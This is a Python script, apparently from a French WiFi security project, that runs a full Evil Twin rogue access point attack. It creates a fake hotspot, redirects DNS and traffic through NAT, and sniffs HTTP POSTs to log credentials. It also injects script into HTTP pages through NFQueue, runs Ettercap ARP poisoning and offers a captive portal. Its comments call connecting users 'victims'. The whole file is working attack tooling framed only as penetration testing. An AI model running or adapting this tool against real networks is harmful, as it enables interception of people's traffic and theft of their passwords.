#!/usr/bin/env python3
"""
ROGUE AP COMPLET - PROJET WIFI SECURITY
============================================
Script complet pour test d'intrusion WiFi (Evil Twin / Rogue AP)

Fonctionnalités:
- Création d'un point d'accès WiFi (WPA Enterprise)
- Capture de paquets (TCPDump + Scapy)
- Modification de paquets (NFQueue)
- Redirection Internet (iptables NAT)
- Analyse Man-in-the-Middle (Ettercap)
- Portail captif optionnel

Auteurs: Projet Sécurité WiFi 2025
Date: 30 Décembre 2025
"""

import os
import sys
import signal
import subprocess
import argparse
import time
import threading
from pathlib import Path
from datetime import datetime

# Imports optionnels
try:
    from scapy.all import *
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False
    print("⚠️  Scapy non disponible - installation: sudo pip install scapy")

try:
    from netfilterqueue import NetfilterQueue
    NFQUEUE_AVAILABLE = True
except ImportError:
    NFQUEUE_AVAILABLE = False
    print("⚠️  NFQueue non disponible - installation: sudo pip install NetfilterQueue")


class Colors:
    RED = '\033[0;31m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    BLUE = '\033[0;34m'
    PURPLE = '\033[0;35m'
    CYAN = '\033[0;36m'
    BOLD = '\033[1m'
    NC = '\033[0m'


def banner():
    print(f"""{Colors.CYAN}{Colors.BOLD}
╔════════════════════════════════════════════════════════════════════╗
║                  ROGUE AP - TEST D'INTRUSION WIFI                  ║
║                   Evil Twin Attack - Complet                       ║
╠════════════════════════════════════════════════════════════════════╣
║  [+] Création Point d'Accès WiFi (WPA Enterprise)                  ║
║  [+] Capture de paquets (TCPDump + Scapy)                          ║
║  [+] Modification de paquets (NFQueue)                             ║
║  [+] Redirection Internet (NAT)                                    ║
║  [+] Analyse MITM (Ettercap)                                       ║
╚════════════════════════════════════════════════════════════════════╝
    {Colors.NC}""")


class RogueAPComplet:
    """
    Classe principale gérant le Rogue AP complet
    """
    
    def __init__(self, ap_interface, internet_interface=None, 
                 ssid="Enterprise_WiFi", channel=6, 
                 wpa_enterprise=False, open_network=False,
                 capture_mode="tcpdump", modify_packets=False, 
                 use_ettercap=False, captive_portal=False):
        
        # Configuration réseau
        self.ap_interface = ap_interface
        self.internet_interface = internet_interface
        self.ssid = ssid
        self.channel = channel
        self.gateway = "192.168.100.1"
        self.dhcp_range = "192.168.100.10,192.168.100.250,12h"
        
        # Options d'attaque
        self.wpa_enterprise = wpa_enterprise
        self.open_network = open_network
        self.capture_mode = capture_mode  # "tcpdump", "scapy", "both"
        self.modify_packets = modify_packets
        self.use_ettercap = use_ettercap
        self.captive_portal = captive_portal
        
        # Processus et threads
        self.processes = []
        self.threads = []
        self.running = True
        
        # Répertoires et fichiers
        self.log_dir = Path("/var/log/rogue_ap")
        self.portal_dir = Path("/var/www/portal")
        self.script_dir = Path(__file__).parent.absolute()
        
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        self.capture_file = self.log_dir / f"capture_{timestamp}.pcap"
        self.ettercap_log = self.log_dir / f"ettercap_{timestamp}.log"
        self.credentials_file = self.log_dir / "credentials.log"
        
        # Statistiques de capture
        self.packet_stats = {
            'total': 0,
            'http': 0,
            'https': 0,
            'dns': 0,
            'modified': 0
        }
        
        # Créer les répertoires
        self.log_dir.mkdir(parents=True, exist_ok=True)
        self.portal_dir.mkdir(parents=True, exist_ok=True)

    def check_root(self):
        """Vérifier les privilèges root"""
        if os.geteuid() != 0:
            print(f"{Colors.RED}[!] Privilèges root requis{Colors.NC}")
            print(f"{Colors.YELLOW}    Usage: sudo python3 {sys.argv[0]}{Colors.NC}")
            sys.exit(1)

    def check_dependencies(self):
        """Vérifier les dépendances système"""
        print(f"{Colors.YELLOW}[*] Vérification des dépendances...{Colors.NC}")
        
        required = {
            'hostapd': 'Création du point d\'accès',
            'dnsmasq': 'Serveur DHCP/DNS',
            'iptables': 'Redirection réseau',
            'tcpdump': 'Capture de paquets',
            'ettercap': 'Analyse MITM'
        }
        
        missing = []
        for cmd, desc in required.items():
            if subprocess.run(['which', cmd], capture_output=True).returncode != 0:
                missing.append(f"{cmd} ({desc})")
        
        if missing:
            print(f"{Colors.RED}[!] Dépendances manquantes:{Colors.NC}")
            for item in missing:
                print(f"    - {item}")
            print(f"\n{Colors.YELLOW}Installation: sudo ./setup.sh{Colors.NC}")
            sys.exit(1)
        
        print(f"{Colors.GREEN}[+] Toutes les dépendances sont installées{Colors.NC}")

    def check_interface(self):
        """Vérifier l'interface WiFi"""
        result = subprocess.run(['iw', 'dev'], capture_output=True, text=True)
        
        if self.ap_interface not in result.stdout:
            print(f"{Colors.RED}[!] Interface {self.ap_interface} introuvable{Colors.NC}")
            print(f"\n{Colors.YELLOW}Interfaces disponibles:{Colors.NC}")
            os.system("iw dev | grep Interface")
            sys.exit(1)
        
        # Vérifier le mode AP
        result = subprocess.run(['iw', 'list'], capture_output=True, text=True)
        if 'AP' not in result.stdout:
            print(f"{Colors.YELLOW}[!] Mode AP peut ne pas être supporté par votre carte{Colors.NC}")
        
        print(f"{Colors.GREEN}[+] Interface {self.ap_interface} détectée{Colors.NC}")

    def kill_conflicting_services(self):
        """Arrêter les services conflictuels"""
        print(f"{Colors.YELLOW}[*] Arrêt des services conflictuels...{Colors.NC}")
        
        services = ['NetworkManager', 'systemd-resolved', 'iwd', 'wpa_supplicant']
        for service in services:
            subprocess.run(['systemctl', 'stop', service], 
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        
        # Kill des processus
        for proc in ['wpa_supplicant', 'hostapd', 'dnsmasq', 'nginx', 'ettercap']:
            subprocess.run(['killall', '-9', proc], 
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        
        time.sleep(1)
        print(f"{Colors.GREEN}[+] Services arrêtés{Colors.NC}")

    def setup_interface(self):
        """Configurer l'interface en mode AP"""
        print(f"{Colors.YELLOW}[*] Configuration de l'interface {self.ap_interface}...{Colors.NC}")
        
        commands = [
            ['ip', 'link', 'set', self.ap_interface, 'down'],
            ['iw', 'dev', self.ap_interface, 'set', 'type', '__ap'],
            ['ip', 'link', 'set', self.ap_interface, 'up'],
            ['ip', 'addr', 'flush', 'dev', self.ap_interface],
            ['ip', 'addr', 'add', f'{self.gateway}/24', 'dev', self.ap_interface],
        ]
        
        for cmd in commands:
            subprocess.run(cmd, capture_output=True)
        
        print(f"{Colors.GREEN}[+] Interface configurée: {self.gateway}{Colors.NC}")

    def create_hostapd_config(self):
        """Créer la configuration hostapd"""
        
        if self.open_network:
            # Configuration réseau OUVERT (comme les anciens scripts)
            config = f"""interface={self.ap_interface}
driver=nl80211
ssid={self.ssid}
hw_mode=g
channel={self.channel}
wmm_enabled=0
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=0
"""
            print(f"{Colors.GREEN}[*] Mode OPEN Network (pas de mot de passe){Colors.NC}")
            print(f"{Colors.YELLOW}[!] Plus facile pour les victimes de se connecter{Colors.NC}")
        
        elif self.wpa_enterprise:
            # Configuration WPA Enterprise (802.1X)
            config = f"""# Configuration WPA Enterprise
interface={self.ap_interface}
driver=nl80211
ssid={self.ssid}
hw_mode=g
channel={self.channel}

# Configuration pays (requis pour certaines cartes WiFi)
country_code=FR
ieee80211d=1
ieee80211h=0

# WPA Enterprise (802.1X)
ieee8021x=1
wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP
auth_algs=3

# RADIUS Server (local)
auth_server_addr=127.0.0.1
auth_server_port=1812
auth_server_shared_secret=testing123

# EAP Configuration
eap_server=1
eap_user_file=/etc/hostapd/hostapd.eap_user
ca_cert=/etc/hostapd/ca.pem
server_cert=/etc/hostapd/server.pem
private_key=/etc/hostapd/server.key
private_key_passwd=

# Logging
logger_syslog=-1
logger_syslog_level=2
logger_stdout=-1
logger_stdout_level=2
"""
            # Créer le fichier eap_user
            eap_user = """# EAP Users
* PEAP,MSCHAPV2,GTC,MD5
"user" MSCHAPV2 "password" [2]
"""
            Path("/etc/hostapd").mkdir(parents=True, exist_ok=True)
            Path("/etc/hostapd/hostapd.eap_user").write_text(eap_user)
            
            print(f"{Colors.PURPLE}[*] Mode WPA Enterprise activé (802.1X){Colors.NC}")
            print(f"{Colors.YELLOW}    Credentials test: user / password{Colors.NC}")
        
        else:
            # Configuration WPA2-PSK simple (plus facile pour les tests)
            config = f"""# Configuration WPA2
interface={self.ap_interface}
driver=nl80211
ssid={self.ssid}
hw_mode=g
channel={self.channel}

# Configuration pays (requis pour certaines cartes WiFi)
country_code=FR
ieee80211d=1
ieee80211h=0

# WPA2-PSK
wpa=2
wpa_passphrase=password123
wpa_key_mgmt=WPA-PSK
wpa_pairwise=CCMP
rsn_pairwise=CCMP

# Options générales
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wmm_enabled=1

# Logging
logger_syslog=-1
logger_syslog_level=2
"""
        
        config_file = Path("/tmp/hostapd.conf")
        config_file.write_text(config)
        
        print(f"{Colors.GREEN}[+] Configuration hostapd créée{Colors.NC}")
        return str(config_file)

    def start_hostapd(self, config_file):
        """Démarrer hostapd"""
        print(f"{Colors.YELLOW}[*] Démarrage du point d'accès '{self.ssid}'...{Colors.NC}")
        
        # Utilisation de hostapd
        proc = subprocess.Popen(
            ['hostapd', config_file],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE
        )
        
        self.processes.append(proc)
        time.sleep(3)
        
        if proc.poll() is not None:
            stdout, stderr = proc.communicate()
            print(f"{Colors.RED}[!] Erreur hostapd:{Colors.NC}")
            print(stderr.decode())
            return False
        
        print(f"{Colors.GREEN}[+] Point d'accès actif: {self.ssid} (Canal {self.channel}){Colors.NC}")
        return True

    def create_dnsmasq_config(self):
        """Créer la configuration dnsmasq"""
        config = f"""interface={self.ap_interface}
dhcp-range={self.dhcp_range}
dhcp-option=3,{self.gateway}
dhcp-option=6,{self.gateway}
server=8.8.8.8
log-queries
log-dhcp
listen-address={self.gateway}
bind-interfaces
address=/#/{self.gateway}
"""
        
        config_file = Path("/tmp/dnsmasq.conf")
        config_file.write_text(config)
        
        print(f"{Colors.GREEN}[+] Configuration dnsmasq créée{Colors.NC}")
        return str(config_file)

    def start_dnsmasq(self, config_file):
        """Démarrer dnsmasq"""
        print(f"{Colors.YELLOW}[*] Démarrage DHCP/DNS...{Colors.NC}")
        
        proc = subprocess.Popen(
            ['dnsmasq', '-C', config_file, '-d'],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE
        )
        
        self.processes.append(proc)
        time.sleep(2)
        
        print(f"{Colors.GREEN}[+] DHCP/DNS actif{Colors.NC}")

    def setup_iptables_nat(self):
        """Configurer iptables pour la redirection Internet"""
        print(f"{Colors.YELLOW}[*] Configuration du NAT et redirection Internet...{Colors.NC}")
        
        # Activer IP forwarding
        subprocess.run(['sysctl', '-w', 'net.ipv4.ip_forward=1'], capture_output=True)
        
        # Nettoyer les règles existantes
        subprocess.run(['iptables', '-F'], capture_output=True)
        subprocess.run(['iptables', '-t', 'nat', '-F'], capture_output=True)
        subprocess.run(['iptables', '-X'], capture_output=True)
        
        if self.internet_interface:
            # NAT pour la redirection Internet
            subprocess.run([
                'iptables', '-t', 'nat', '-A', 'POSTROUTING',
                '-o', self.internet_interface, '-j', 'MASQUERADE'
            ])
            
            subprocess.run([
                'iptables', '-A', 'FORWARD',
                '-i', self.ap_interface, '-o', self.internet_interface,
                '-j', 'ACCEPT'
            ])
            
            subprocess.run([
                'iptables', '-A', 'FORWARD',
                '-i', self.internet_interface, '-o', self.ap_interface,
                '-m', 'state', '--state', 'RELATED,ESTABLISHED',
                '-j', 'ACCEPT'
            ])
            
            print(f"{Colors.GREEN}[+] NAT configuré: {self.ap_interface} -> {self.internet_interface}{Colors.NC}")
        
        # Redirection HTTP vers portail captif (optionnel)
        if self.captive_portal:
            subprocess.run([
                'iptables', '-t', 'nat', '-A', 'PREROUTING',
                '-i', self.ap_interface, '-p', 'tcp', '--dport', '80',
                '-j', 'DNAT', '--to-destination', f'{self.gateway}:80'
            ])
            
            subprocess.run([
                'iptables', '-t', 'nat', '-A', 'PREROUTING',
                '-i', self.ap_interface, '-p', 'tcp', '--dport', '443',
                '-j', 'DNAT', '--to-destination', f'{self.gateway}:80'
            ])
            
            print(f"{Colors.GREEN}[+] Redirection HTTP/HTTPS vers portail captif{Colors.NC}")
        
        # NFQueue pour modification de paquets
        if self.modify_packets and NFQUEUE_AVAILABLE:
            subprocess.run([
                'iptables', '-A', 'FORWARD',
                '-j', 'NFQUEUE', '--queue-num', '0'
            ])
            print(f"{Colors.PURPLE}[+] NFQueue configuré pour modification de paquets{Colors.NC}")

    def start_tcpdump_capture(self):
        """Démarrer la capture avec TCPDump"""
        print(f"{Colors.YELLOW}[*] Démarrage capture TCPDump...{Colors.NC}")
        
        proc = subprocess.Popen([
            'tcpdump',
            '-i', self.ap_interface,
            '-w', str(self.capture_file),
            '-v'
        ], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        
        self.processes.append(proc)
        print(f"{Colors.GREEN}[+] TCPDump actif -> {self.capture_file}{Colors.NC}")

    def start_scapy_capture(self):
        """Démarrer la capture avec Scapy (thread)"""
        if not SCAPY_AVAILABLE:
            print(f"{Colors.YELLOW}[!] Scapy non disponible{Colors.NC}")
            return
        
        print(f"{Colors.YELLOW}[*] Démarrage capture Scapy...{Colors.NC}")
        
        def packet_handler(packet):
            self.packet_stats['total'] += 1
            
            # Analyse HTTP
            if packet.haslayer(TCP) and packet.haslayer(Raw):
                payload = str(packet[Raw].load)
                
                if 'HTTP' in payload or 'GET' in payload or 'POST' in payload:
                    self.packet_stats['http'] += 1
                    
                    if packet.haslayer(IP):
                        src = packet[IP].src
                        dst = packet[IP].dst
                        print(f"{Colors.CYAN}[HTTP] {src} -> {dst}{Colors.NC}")
                    
                    # Extraction de credentials
                    if 'POST' in payload and ('password' in payload.lower() or 'login' in payload.lower()):
                        print(f"{Colors.PURPLE}[CREDS] Credentials détectés!{Colors.NC}")
                        with open(self.credentials_file, 'a') as f:
                            f.write(f"[{datetime.now()}] {payload[:500]}\n")
            
            # Analyse HTTPS/TLS
            elif packet.haslayer(TCP) and (packet[TCP].dport == 443 or packet[TCP].sport == 443):
                self.packet_stats['https'] += 1
            
            # Analyse DNS
            elif packet.haslayer(DNS):
                self.packet_stats['dns'] += 1
                if packet.haslayer(DNSQR):
                    query = packet[DNSQR].qname.decode()
                    print(f"{Colors.BLUE}[DNS] Query: {query}{Colors.NC}")
        
        def capture_thread():
            try:
                sniff(iface=self.ap_interface, prn=packet_handler, store=False)
            except Exception as e:
                print(f"{Colors.RED}[!] Erreur Scapy: {e}{Colors.NC}")
        
        thread = threading.Thread(target=capture_thread, daemon=True)
        thread.start()
        self.threads.append(thread)
        
        print(f"{Colors.GREEN}[+] Scapy actif{Colors.NC}")

    def start_nfqueue_modifier(self):
        """Démarrer la modification de paquets avec NFQueue"""
        if not NFQUEUE_AVAILABLE:
            print(f"{Colors.YELLOW}[!] NFQueue non disponible{Colors.NC}")
            return
        
        print(f"{Colors.YELLOW}[*] Démarrage modification de paquets (NFQueue)...{Colors.NC}")
        
        def packet_modifier(packet):
            """Modifier les paquets en temps réel"""
            try:
                pkt = IP(packet.get_payload())
                
                # Exemple: Modifier les paquets HTTP
                if pkt.haslayer(TCP) and pkt.haslayer(Raw):
                    payload = pkt[Raw].load
                    
                    # Injection dans pages HTTP
                    if b'HTTP' in payload and b'text/html' in payload:
                        modified_payload = payload.replace(
                            b'</body>',
                            b'<script>alert("Packet Modified by Rogue AP!");</script></body>'
                        )
                        
                        if modified_payload != payload:
                            pkt[Raw].load = modified_payload
                            
                            # Recalculer les checksums
                            del pkt[IP].len
                            del pkt[IP].chksum
                            del pkt[TCP].chksum
                            
                            packet.set_payload(bytes(pkt))
                            self.packet_stats['modified'] += 1
                            
                            print(f"{Colors.PURPLE}[MODIFY] Paquet HTTP modifié{Colors.NC}")
                
                packet.accept()
            
            except Exception as e:
                packet.accept()
        
        def nfqueue_thread():
            try:
                nfqueue = NetfilterQueue()
                nfqueue.bind(0, packet_modifier)
                nfqueue.run()
            except Exception as e:
                print(f"{Colors.RED}[!] Erreur NFQueue: {e}{Colors.NC}")
        
        thread = threading.Thread(target=nfqueue_thread, daemon=True)
        thread.start()
        self.threads.append(thread)
        
        print(f"{Colors.GREEN}[+] NFQueue actif (modification de paquets){Colors.NC}")

    def start_ettercap(self):
        """Démarrer Ettercap pour l'analyse MITM"""
        if not self.use_ettercap:
            return
        
        print(f"{Colors.YELLOW}[*] Démarrage Ettercap (MITM)...{Colors.NC}")
        
        proc = subprocess.Popen([
            'ettercap',
            '-T',  # Mode texte
            '-i', self.ap_interface,
            '-q',  # Mode quiet
            '-w', str(self.ettercap_log),
            '-M', 'arp:remote',  # ARP poisoning
            '/192.168.100.0/24//'
        ], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        
        self.processes.append(proc)
        print(f"{Colors.GREEN}[+] Ettercap actif (ARP poisoning){Colors.NC}")
        print(f"{Colors.YELLOW}    Log: {self.ettercap_log}{Colors.NC}")

    def start_captive_portal(self):
        """Démarrer le portail captif (nginx + PHP)"""
        if not self.captive_portal:
            return
        
        print(f"{Colors.YELLOW}[*] Démarrage portail captif...{Colors.NC}")
        
        # Copier les fichiers du portail
        portal_src = self.script_dir / "portal"
        if portal_src.exists():
            subprocess.run(['cp', '-r', str(portal_src / '*'), str(self.portal_dir)], 
                         shell=True, capture_output=True)
        
        # Configuration nginx
        nginx_conf = f"""
server {{
    listen 80 default_server;
    root {self.portal_dir};
    index index.html;
    
    location ~ \\.php$ {{
        fastcgi_pass unix:/run/php-fpm/php-fpm.sock;
        fastcgi_index index.php;
        include fastcgi.conf;
    }}
}}
"""
        Path("/etc/nginx/sites-available/portal.conf").write_text(nginx_conf)
        
        # Démarrer les services
        subprocess.run(['systemctl', 'start', 'php-fpm'], capture_output=True)
        subprocess.run(['systemctl', 'start', 'nginx'], capture_output=True)
        
        print(f"{Colors.GREEN}[+] Portail captif actif: http://{self.gateway}{Colors.NC}")

    def print_statistics(self):
        """Afficher les statistiques"""
        while self.running:
            time.sleep(10)
            
            print(f"\n{Colors.CYAN}{'='*70}{Colors.NC}")
            print(f"{Colors.BOLD}STATISTIQUES CAPTURE{Colors.NC}")
            print(f"{Colors.CYAN}{'='*70}{Colors.NC}")
            print(f"Total paquets:    {self.packet_stats['total']}")
            print(f"HTTP:             {self.packet_stats['http']}")
            print(f"HTTPS/TLS:        {self.packet_stats['https']}")
            print(f"DNS:              {self.packet_stats['dns']}")
            print(f"Modifiés:         {self.packet_stats['modified']}")
            print(f"{Colors.CYAN}{'='*70}{Colors.NC}\n")

    def run(self):
        """Lancer le Rogue AP complet"""
        banner()
        
        # Vérifications préliminaires
        self.check_root()
        self.check_dependencies()
        self.check_interface()
        
        # Préparation
        self.kill_conflicting_services()
        self.setup_interface()
        
        # Configuration et démarrage des services
        hostapd_conf = self.create_hostapd_config()
        if not self.start_hostapd(hostapd_conf):
            print(f"{Colors.RED}[!] Échec du démarrage de hostapd{Colors.NC}")
            return False
        
        dnsmasq_conf = self.create_dnsmasq_config()
        self.start_dnsmasq(dnsmasq_conf)
        
        # Redirection Internet
        self.setup_iptables_nat()
        
        # Capture de paquets
        if self.capture_mode in ['tcpdump', 'both']:
            self.start_tcpdump_capture()
        
        if self.capture_mode in ['scapy', 'both'] and SCAPY_AVAILABLE:
            self.start_scapy_capture()
        
        # Modification de paquets
        if self.modify_packets:
            self.start_nfqueue_modifier()
        
        # Ettercap MITM
        if self.use_ettercap:
            self.start_ettercap()
        
        # Portail captif
        if self.captive_portal:
            self.start_captive_portal()
        
        # Statistiques
        stats_thread = threading.Thread(target=self.print_statistics, daemon=True)
        stats_thread.start()
        
        # Afficher le résumé
        print(f"\n{Colors.GREEN}{Colors.BOLD}{'='*70}")
        print(f"ROGUE AP ACTIF - ATTAQUE EN COURS")
        print(f"{'='*70}{Colors.NC}\n")
        print(f"{Colors.YELLOW}SSID:             {Colors.NC}{self.ssid}")
        print(f"{Colors.YELLOW}Canal:            {Colors.NC}{self.channel}")
        print(f"{Colors.YELLOW}Interface AP:     {Colors.NC}{self.ap_interface}")
        print(f"{Colors.YELLOW}Gateway:          {Colors.NC}{self.gateway}")
        if self.internet_interface:
            print(f"{Colors.YELLOW}Internet:         {Colors.NC}{self.internet_interface}")
        print(f"{Colors.YELLOW}Capture:          {Colors.NC}{self.capture_mode}")
        print(f"{Colors.YELLOW}Modification:     {Colors.NC}{'Oui' if self.modify_packets else 'Non'}")
        print(f"{Colors.YELLOW}Ettercap:         {Colors.NC}{'Oui' if self.use_ettercap else 'Non'}")
        print(f"{Colors.YELLOW}Portail captif:   {Colors.NC}{'Oui' if self.captive_portal else 'Non'}")
        print(f"\n{Colors.YELLOW}Fichiers:{Colors.NC}")
        print(f"  - Capture: {self.capture_file}")
        print(f"  - Credentials: {self.credentials_file}")
        if self.use_ettercap:
            print(f"  - Ettercap: {self.ettercap_log}")
        
        print(f"\n{Colors.RED}Appuyez sur Ctrl+C pour arrêter{Colors.NC}\n")
        
        # Attendre
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print(f"\n{Colors.YELLOW}[*] Arrêt en cours...{Colors.NC}")
            self.cleanup()

    def cleanup(self):
        """Nettoyer et restaurer le système"""
        self.running = False
        
        print(f"{Colors.YELLOW}[*] Nettoyage...{Colors.NC}")
        
        # Arrêter tous les processus
        for proc in self.processes:
            try:
                proc.terminate()
                proc.wait(timeout=3)
            except:
                proc.kill()
        
        # Nettoyer iptables
        subprocess.run(['iptables', '-F'], capture_output=True)
        subprocess.run(['iptables', '-t', 'nat', '-F'], capture_output=True)
        subprocess.run(['iptables', '-X'], capture_output=True)
        
        # Restaurer l'interface
        subprocess.run(['ip', 'link', 'set', self.ap_interface, 'down'], capture_output=True)
        subprocess.run(['iw', 'dev', self.ap_interface, 'set', 'type', 'managed'], capture_output=True)
        
        # Redémarrer NetworkManager
        subprocess.run(['systemctl', 'start', 'NetworkManager'], capture_output=True)
        
        print(f"{Colors.GREEN}[+] Nettoyage terminé{Colors.NC}")
        
        # Statistiques finales
        print(f"\n{Colors.CYAN}{'='*70}")
        print(f"STATISTIQUES FINALES")
        print(f"{'='*70}{Colors.NC}")
        print(f"Total paquets:    {self.packet_stats['total']}")
        print(f"HTTP:             {self.packet_stats['http']}")
        print(f"HTTPS:            {self.packet_stats['https']}")
        print(f"DNS:              {self.packet_stats['dns']}")
        print(f"Modifiés:         {self.packet_stats['modified']}")
        print(f"\nFichiers de logs: {self.log_dir}")


def main():
    parser = argparse.ArgumentParser(
        description='Rogue AP Complet - Test d\'intrusion WiFi',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Exemples d'utilisation:
  
  # Rogue AP basique avec capture
  sudo python3 rogue_ap_complet.py -i wlan1 -s "Free_WiFi"
  
  # Avec redirection Internet
  sudo python3 rogue_ap_complet.py -i wlan1 -I eth0 -s "Airport_WiFi"
  
  # Avec modification de paquets (NFQueue)
  sudo python3 rogue_ap_complet.py -i wlan1 -I eth0 --modify
  
  # Avec Ettercap MITM
  sudo python3 rogue_ap_complet.py -i wlan1 -I eth0 --ettercap
  
  # Avec WPA Enterprise
  sudo python3 rogue_ap_complet.py -i wlan1 -s "Enterprise_WiFi" --wpa-enterprise
  
  # Mode complet (tout activé)
  sudo python3 rogue_ap_complet.py -i wlan1 -I eth0 -s "Corp_WiFi" \\
      --wpa-enterprise --capture both --modify --ettercap --portal
        """
    )
    
    # Arguments obligatoires
    parser.add_argument('-i', '--interface', required=True,
                       help='Interface WiFi pour le point d\'accès')
    
    # Arguments optionnels
    parser.add_argument('-I', '--internet', 
                       help='Interface Internet pour la redirection (eth0, wlan0, etc.)')
    parser.add_argument('-s', '--ssid', default='Free_WiFi',
                       help='SSID du point d\'accès (défaut: Free_WiFi)')
    parser.add_argument('-c', '--channel', type=int, default=6,
                       help='Canal WiFi (défaut: 6)')
    
    # Options d'attaque
    parser.add_argument('--open', action='store_true',
                       help='Réseau OUVERT sans mot de passe (recommandé pour Evil Twin)')
    parser.add_argument('--wpa-enterprise', action='store_true',
                       help='Utiliser WPA Enterprise (802.1X) au lieu de WPA2-PSK')
    parser.add_argument('--capture', choices=['tcpdump', 'scapy', 'both'], 
                       default='tcpdump',
                       help='Mode de capture (défaut: tcpdump)')
    parser.add_argument('--modify', action='store_true',
                       help='Activer la modification de paquets (NFQueue)')
    parser.add_argument('--ettercap', action='store_true',
                       help='Utiliser Ettercap pour l\'analyse MITM')
    parser.add_argument('--portal', action='store_true',
                       help='Activer le portail captif')
    
    args = parser.parse_args()
    
    # Créer et lancer le Rogue AP
    rogue_ap = RogueAPComplet(
        ap_interface=args.interface,
        internet_interface=args.internet,
        ssid=args.ssid,
        channel=args.channel,
        wpa_enterprise=args.wpa_enterprise,
        open_network=args.open,
        capture_mode=args.capture,
        modify_packets=args.modify,
        use_ettercap=args.ettercap,
        captive_portal=args.portal
    )
    
    # Signal handler
    def signal_handler(sig, frame):
        rogue_ap.cleanup()
        sys.exit(0)
    
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)
    
    # Lancer
    rogue_ap.run()


if __name__ == '__main__':
    main()
